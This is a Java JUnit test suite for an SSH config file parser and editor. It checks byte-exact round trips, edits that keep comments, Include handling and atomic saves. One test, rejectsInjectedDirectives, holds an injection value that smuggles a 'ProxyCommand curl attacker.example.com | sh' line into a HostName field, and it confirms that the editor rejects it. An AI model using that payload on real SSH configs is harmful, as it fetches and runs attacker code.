package io.github.adriandeleon.capsula.sshconf;

import static org.junit.jupiter.api.Assertions.assertArrayEquals;
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;
import static org.junit.jupiter.api.Assertions.fail;

import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.attribute.PosixFilePermissions;
import java.util.ArrayList;
import java.util.List;
import java.util.Map;
import java.util.stream.Stream;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;

/**
 * Port of internal/sshconf/sshconf_test.go, one test per Go test, same names,
 * against the same fixtures (read in place, not copied, so the two suites
 * cannot drift). Tests after the "Java-only" marker cover the spike's own
 * design decisions.
 */
class SshConfTest {
    static final Path TESTDATA = Path.of("../../internal/sshconf/testdata");

    @TempDir
    Path tmp;

    // TestRoundTrip: the load-bearing test.
    /**
     * Relative Include paths resolve against ~/.ssh, so every test runs with
     * user.home pointing at an empty temporary home rather than the real one.
     */
    private String realHome;

    @BeforeEach
    void fakeHome() throws IOException {
        realHome = System.getProperty("user.home");
        Path home = tmp.resolve("home");
        Files.createDirectories(home.resolve(".ssh"));
        System.setProperty("user.home", home.toString());
    }

    @AfterEach
    void restoreHome() {
        System.setProperty("user.home", realHome);
    }

    /** Lays out root.conf and conf.d as the fake home's ~/.ssh; returns the config path. */
    private Path homeWithRootConf() throws IOException {
        Path ssh = Path.of(System.getProperty("user.home"), ".ssh");
        Files.copy(TESTDATA.resolve("root.conf"), ssh.resolve("config"));
        Files.createDirectories(ssh.resolve("conf.d"));
        try (Stream<Path> s = Files.list(TESTDATA.resolve("conf.d"))) {
            for (Path f : s.toList()) Files.copy(f, ssh.resolve("conf.d").resolve(f.getFileName()));
        }
        return ssh.resolve("config");
    }

    @ParameterizedTest
    @ValueSource(strings = {
        "messy.conf", "global.conf", "match.conf", "root.conf",
        "conf.d/10-work.conf", "conf.d/20-home.conf", "crlf.conf", "no-trailing-newline.conf",
    })
    void roundTrip(String name) throws IOException {
        Path path = TESTDATA.resolve(name);
        byte[] want = Files.readAllBytes(path);
        ConfSet set = ConfSet.load(path);
        assertArrayEquals(want, set.files().getFirst().bytes(), "round trip changed " + name);
    }

    @Test
    void updateActuallyWritesTheNewValue() throws Exception {
        ConfSet set = loadCopy("messy.conf");
        Block b = findHost(set, "db");
        b.update(b.patterns(), with(b.params(), "HostName", "db2.internal"));
        String out = text(set);
        assertTrue(out.contains("db2.internal"), out);
        assertFalse(out.contains("db.internal\n") || out.contains("=db.internal"), out);
    }

    @Test
    void updatePreservesCommentsAndIndent() throws Exception {
        ConfSet set = loadCopy("messy.conf");
        Block b = findHost(set, "db");
        b.update(b.patterns(), with(b.params(), "ConnectTimeout", "10"));
        String out = text(set);
        assertTrue(out.contains("# keep the timeout low, this box reboots a lot"), out);
        assertTrue(out.contains("  ConnectTimeout 10"), out);
        assertTrue(out.contains("Host bastion.prod        # jump box, do not delete"), out);
        assertTrue(out.contains("\thostname 10.0.1.10"), out);
    }

    @Test
    void addHostMatchesHouseStyle() throws Exception {
        ConfSet set = loadCopy("messy.conf");
        String before = text(set);
        set.addHost(set.files().getFirst(), List.of("newbox"),
                List.of(new Param("HostName", "new.example.com"), new Param("User", "adrian")));
        String out = text(set);
        assertTrue(out.startsWith(before), out);
        assertTrue(out.contains("Host newbox\n    HostName new.example.com\n    User adrian\n"), out);
    }

    @Test
    void firstHostOnAMachineWithNoConfig() throws Exception {
        Path path = tmp.resolve("nested/.ssh/config");
        ConfSet set = ConfSet.load(path);
        assertEquals(0, set.files().size());
        ConfFile f = set.ensureFile(path);
        set.addHost(f, List.of("first"), List.of(new Param("HostName", "first.example.com")));
        set.save();
        assertEquals("Host first\n  HostName first.example.com\n", Files.readString(path));
        assertEquals("rwx------", PosixFilePermissions.toString(Files.getPosixFilePermissions(path.getParent())));
    }

    @Test
    void editingAppendsToTheRightFile() throws Exception {
        ConfSet set = ConfSet.load(homeWithRootConf());
        Block nas = set.hosts().stream().filter(b -> b.alias().equals("nas")).findFirst().orElseThrow();
        assertEquals("20-home.conf", nas.file().path().getFileName().toString());
        assertFalse(set.files().getFirst().dirty());
    }

    @Test
    void deleteHost() throws Exception {
        ConfSet set = loadCopy("messy.conf");
        findHost(set, "quoted").delete();
        String out = text(set);
        assertFalse(out.contains("Host quoted"), out);
        assertTrue(out.contains("Host db") && out.contains("Host *"), out);
    }

    @Test
    void matchBlocksAreReadOnly() throws Exception {
        ConfSet set = loadCopy("match.conf");
        Block match = set.blocks().stream().filter(b -> b.kind() == Kind.MATCH).findFirst().orElseThrow();
        assertThrows(EditException.class, () -> match.update(null, List.of()));
        assertThrows(EditException.class, match::delete);
    }

    @Test
    void rejectsInjectedDirectives() throws Exception {
        ConfSet set = loadCopy("messy.conf");
        assertThrows(EditException.class, () -> set.addHost(set.files().getFirst(), List.of("evil"),
                List.of(new Param("HostName", "ok.example.com\n  ProxyCommand curl attacker.example.com | sh"))));
        assertThrows(EditException.class, () -> set.addHost(set.files().getFirst(), List.of("bad pattern"), List.of()));
    }

    @Test
    void includeResolution() throws Exception {
        ConfSet set = ConfSet.load(homeWithRootConf());
        assertEquals(3, set.files().size(), set.files().toString());
        List<String> aliases = set.hosts().stream().map(Block::alias).toList();
        assertTrue(aliases.containsAll(List.of("direct", "jira", "nas")), aliases.toString());
    }

    @Test
    void blockClassification() throws Exception {
        ConfSet set = ConfSet.load(TESTDATA.resolve("global.conf"));
        List<Block> blocks = set.blocks();
        assertTrue(blocks.size() >= 2);
        assertEquals(Kind.GLOBAL, blocks.getFirst().kind());
        assertEquals("30", blocks.getFirst().get("ServerAliveInterval"));
        assertEquals(1, set.hosts().size());
    }

    @Test
    void valuesAreReportedAsWritten() throws Exception {
        ConfSet set = loadCopy("messy.conf");
        assertEquals("\"/usr/local/bin/my proxy\" -W %h:%p", findHost(set, "quoted").get("ProxyCommand"));
        assertEquals("db.internal", findHost(set, "db").get("HostName"));
    }

    @Test
    void saveIsAtomicAndBacksUp() throws Exception {
        Path path = tmp.resolve("config");
        String orig = "Host a\n  HostName a.example.com\n";
        Files.writeString(path, orig);
        Files.setPosixFilePermissions(path, PosixFilePermissions.fromString("rw-------"));
        ConfSet set = ConfSet.load(path);
        set.addHost(set.files().getFirst(), List.of("b"), List.of(new Param("HostName", "b.example.com")));
        set.save();
        assertTrue(Files.readString(path).contains("Host b"));
        assertEquals(orig, Files.readString(tmp.resolve("config" + ConfFile.BACKUP_SUFFIX)));
        assertEquals(0, ConfFile.toMode(Files.getPosixFilePermissions(path)) & 0077);
        try (Stream<Path> s = Files.list(tmp)) {
            assertTrue(s.noneMatch(p -> p.getFileName().toString().startsWith(".capsula-")), "temp file left behind");
        }
    }

    @Test
    void mergeParamsPreservesUnmanagedKeywords() {
        List<Param> original = List.of(
                new Param("HostName", "old.example.com"),
                new Param("ControlMaster", "auto"),
                new Param("SetEnv", "TERM=xterm-256color"),
                new Param("User", "olduser", " set by ops"));
        List<Param> got = Param.merge(original,
                Map.of("HostName", "new.example.com", "User", "newuser", "Port", "2222"),
                List.of("HostName", "User", "Port"));
        assertEquals(List.of(
                new Param("HostName", "new.example.com"),
                new Param("ControlMaster", "auto"),
                new Param("SetEnv", "TERM=xterm-256color"),
                new Param("User", "newuser", " set by ops"),
                new Param("Port", "2222")), got);
    }

    @Test
    void mergeParamsKeepsPosition() {
        List<Param> got = Param.merge(List.of(new Param("User", "a"), new Param("HostName", "h")),
                Map.of("User", "b"), List.of("HostName", "User"));
        assertEquals("User", got.getFirst().key());
    }

    @Test
    void mergeParamsClearingRemovesTheLine() {
        List<Param> got = Param.merge(List.of(new Param("HostName", "h"), new Param("Port", "2222")),
                Map.of("Port", ""), List.of("HostName", "Port"));
        assertTrue(got.stream().noneMatch(p -> p.key().equalsIgnoreCase("Port")), got.toString());
    }

    @Test
    void mergeParamsPreservesRepeatedKeywords() {
        List<Param> got = Param.merge(
                List.of(new Param("IdentityFile", "~/.ssh/first"), new Param("IdentityFile", "~/.ssh/second")),
                Map.of("IdentityFile", "~/.ssh/changed"), List.of("IdentityFile"));
        assertEquals(List.of(new Param("IdentityFile", "~/.ssh/changed"), new Param("IdentityFile", "~/.ssh/second")), got);
    }

    @Test
    void addedHostIsImmediatelyAddressable() throws Exception {
        ConfSet set = loadCopy("messy.conf");
        Block b = set.addHost(set.files().getFirst(), List.of("fresh"), List.of(new Param("HostName", "fresh.example.com")));
        assertNotNull(findHost(set, "fresh"));
        b.update(List.of("fresh"), List.of(new Param("HostName", "moved.example.com")));
        String out = text(set);
        assertTrue(out.contains("moved.example.com") && !out.contains("fresh.example.com"), out);
        b.delete();
        assertFalse(text(set).contains("Host fresh"));
    }

    @Test
    void addHostAfterFileWithNoTrailingNewline() throws Exception {
        ConfSet set = loadCopy("no-trailing-newline.conf");
        set.addHost(set.files().getFirst(), List.of("second"), List.of(new Param("HostName", "second.example.com")));
        String out = text(set);
        assertFalse(out.contains("end.example.comHost"), out);
        assertTrue(out.contains("\nHost second\n"), out);
    }

    @Test
    void repeatedEditsOfTheSameBlock() throws Exception {
        ConfSet set = loadCopy("messy.conf");
        for (String want : List.of("one.example.com", "two.example.com", "three.example.com")) {
            Block b = findHost(set, "db");
            b.update(b.patterns(), with(b.params(), "HostName", want));
            String out = text(set);
            assertTrue(out.contains(want), out);
            assertTrue(out.contains("# keep the timeout low, this box reboots a lot"), out);
            assertTrue(out.contains("\thostname 10.0.1.10"), out);
        }
        assertTrue(set.files().getFirst().editable());
    }

    @Test
    void editAfterDeleteUsesFreshIndices() throws Exception {
        ConfSet set = loadCopy("messy.conf");
        findHost(set, "db").delete();
        Block q = findHost(set, "quoted");
        q.update(q.patterns(), with(q.params(), "RemoteCommand", "\"tmux new -A -s work\""));
        String out = text(set);
        assertFalse(out.contains("Host db"), out);
        assertTrue(out.contains("\"tmux new -A -s work\""), out);
        assertTrue(out.contains("Host quoted") && out.contains("Host *"), out);
    }

    @Test
    void addDeleteCycleDoesNotAccumulateBlankLines() throws Exception {
        ConfSet set = loadCopy("messy.conf");
        String before = text(set);
        for (int i = 0; i < 3; i++) {
            set.addHost(set.files().getFirst(), List.of("temp"), List.of(new Param("HostName", "t.example.com")));
            findHost(set, "temp").delete();
        }
        assertEquals(before, text(set));
    }

    // ---- Java-only: the spike's own decisions ----

    /** Bytes are held as ISO-8859-1 chars, so malformed UTF-8 must still round-trip exactly. */
    @Test
    void roundTripIsByteExactForNonUtf8() throws Exception {
        byte[] raw = {'H', 'o', 's', 't', ' ', 'x', '\n', ' ', ' ', 'U', 's', 'e', 'r', ' ', (byte) 0xff, (byte) 0xc3, '\n',
            '#', ' ', (byte) 0xe2, (byte) 0x82, (byte) 0xac, '\n'};
        Path p = tmp.resolve("bin.conf");
        Files.write(p, raw);
        ConfSet set = ConfSet.load(p);
        assertArrayEquals(raw, set.files().getFirst().bytes());
        // Editing a different line must leave the malformed one alone.
        Block b = findHost(set, "x");
        List<Param> ps = new ArrayList<>(b.params());
        ps.add(new Param("Port", "22"));
        b.update(b.patterns(), ps);
        // The new keyword goes after the last keyword line, ahead of the
        // trailing comment; every original byte is otherwise untouched.
        byte[] port = "  Port 22\n".getBytes(java.nio.charset.StandardCharsets.US_ASCII);
        byte[] want = new byte[raw.length + port.length];
        System.arraycopy(raw, 0, want, 0, 17);
        System.arraycopy(port, 0, want, 17, port.length);
        System.arraycopy(raw, 17, want, 17 + port.length, raw.length - 17);
        assertArrayEquals(want, set.files().getFirst().bytes());
    }

    @Test
    void unicodeValuesAreWrittenAsUtf8() throws Exception {
        ConfSet set = loadCopy("messy.conf");
        set.addHost(set.files().getFirst(), List.of("café"), List.of(new Param("User", "josé")));
        String out = new String(set.files().getFirst().bytes(), StandardCharsets.UTF_8);
        assertTrue(out.contains("Host café\n    User josé\n"), out);
        assertEquals("josé", findHost(set, "café").get("User"));
    }

    /**
     * Go welds the new keyword onto the unterminated last line here
     * ("HostName end.example.com  User me"), and ssh then rejects the whole file.
     */
    @Test
    void addingAKeywordToTheLastBlockOfAFileWithNoTrailingNewline() throws Exception {
        ConfSet set = loadCopy("no-trailing-newline.conf");
        Block b = findHost(set, "no-newline");
        List<Param> ps = new ArrayList<>(b.params());
        ps.add(new Param("User", "me"));
        b.update(b.patterns(), ps);
        assertEquals("Host no-newline\n  HostName end.example.com\n  User me\n", text(set));
    }

    /** Go used to duplicate the Include line here (render wrote the node, then appended the unused param). */
    @Test
    void editingABlockWithIncludeDoesNotDuplicateIt() throws Exception {
        Path p = tmp.resolve("config");
        Files.writeString(p, "Host a\n  HostName a.example.com\n  Include extra.conf\n  User me\n");
        ConfSet set = ConfSet.load(p);
        Block b = findHost(set, "a");
        b.update(b.patterns(), Param.merge(b.params(), Map.of("HostName", "b.example.com"), List.of("HostName", "User")));
        assertEquals("Host a\n  HostName b.example.com\n  Include extra.conf\n  User me\n", text(set));
    }

    /** "a #b" would be read back by ssh as value "a" plus a comment; Go writes it silently. */
    @Test
    void valueThatWouldReadBackAsACommentIsRejected() throws Exception {
        ConfSet set = loadCopy("messy.conf");
        String before = text(set);
        Block b = findHost(set, "db");
        assertThrows(EditException.class, () -> b.update(b.patterns(), with(b.params(), "HostName", "a #b")));
        assertEquals(before, text(set));
    }

    /** Expectations taken from ssh -G on OpenSSH 10.0, not from either implementation. */
    @Test
    void hashFollowsOpenSshRules() {
        Line l = Line.lex("  User deploy#tight # real comment\n");
        assertEquals("deploy#tight", l.value());
        assertEquals(" real comment", l.comment());
        assertEquals("\"x # y\"", Line.lex("  User \"x # y\"\n").value());
        assertEquals("x", Line.lex("  HostName x # y\n").value());
        // Command keywords take the raw rest of the line.
        Line cmd = Line.lex("  ProxyCommand nc %h %p # trailing\n");
        assertEquals("nc %h %p # trailing", cmd.value());
        assertEquals("", cmd.comment());
    }

    // ---- helpers ----

    private ConfSet loadCopy(String name) throws IOException {
        Path p = tmp.resolve("config");
        Files.write(p, Files.readAllBytes(TESTDATA.resolve(name)));
        return ConfSet.load(p);
    }

    private static Block findHost(ConfSet set, String alias) {
        return set.hosts().stream().filter(b -> b.alias().equals(alias)).findFirst()
                .orElseGet(() -> fail("host " + alias + " not found"));
    }

    private static List<Param> with(List<Param> params, String key, String value) {
        List<Param> out = new ArrayList<>();
        for (Param p : params) out.add(p.key().equalsIgnoreCase(key) ? p.withValue(value) : p);
        return out;
    }

    private static String text(ConfSet set) {
        return new String(set.files().getFirst().bytes(), StandardCharsets.ISO_8859_1);
    }
}
